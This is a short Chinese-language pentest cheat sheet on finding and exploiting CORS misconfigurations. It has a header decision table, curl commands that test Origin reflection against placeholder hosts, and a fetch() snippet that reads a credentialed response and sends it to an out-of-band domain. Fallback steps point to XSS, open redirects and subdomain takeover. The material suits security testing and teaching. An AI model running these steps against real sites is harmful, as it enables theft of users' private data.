## 决策表

| 响应头 | 含义 | 下一步 |
| --- | --- | --- |
| `ACAO: *` + 无凭据 | 任意源可读公开数据 | 看是否有敏感字段 |
| `ACAO` 反射 Origin | 任意源可读 | 带 Cookie 复测 |
| `ACAO` 反射 + `ACAC: true` | 任意源可带凭据读 | 高价值，构造读取 |
| `ACAO: null` + `ACAC: true` | sandbox iframe / data: 可读 | 低门槛利用 |
| 固定白名单 | 只信任特定域 | 找子域/XSS/开放重定向 |
| 无 ACAO | 浏览器默认禁止 | 转 CSRF/XSS |

## 最小可执行串

```bash
# 换 Origin 看是否反射
curl -sS -D - -o /dev/null 'https://TARGET/ENDPOINT' -H 'Origin: https://EVIL.tld' | grep -i 'access-control'

# 带 Cookie 读响应体
curl -sS 'https://TARGET/ENDPOINT' \
  -H 'Origin: https://EVIL.tld' \
  -H 'Cookie: SESSION=...' -D - | head -20
```

浏览器侧验证：在攻击者源页面执行

```js
fetch('https://TARGET/ENDPOINT', {credentials:'include'})
  .then(r => r.text()).then(t => fetch('https://OAST_DOMAIN/?d='+encodeURIComponent(t)))
```

## 判据

- `hit`：`ACAO` 反射攻击者源 **且** `ACAC: true`，且能读到带凭据的敏感响应
- 只反射但 `ACAC` 缺失：只能读公开数据，按数据敏感度定级
- 假点：`Vary: Origin` 缓存导致第三源拿不到；响应里没有敏感数据
- 预检：复杂请求要 `OPTIONS` 也返回正确头，才在浏览器生效

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 固定白名单 | 找白名单域上的 XSS/开放重定向/子域接管 |
| 只有 `*` | 看数据是否公开；找带凭据的接口 |
| 预检失败 | 换简单请求（GET/表单）绕预检 |
| 有 `Vary: Origin` | 直接请求，不依赖缓存 |
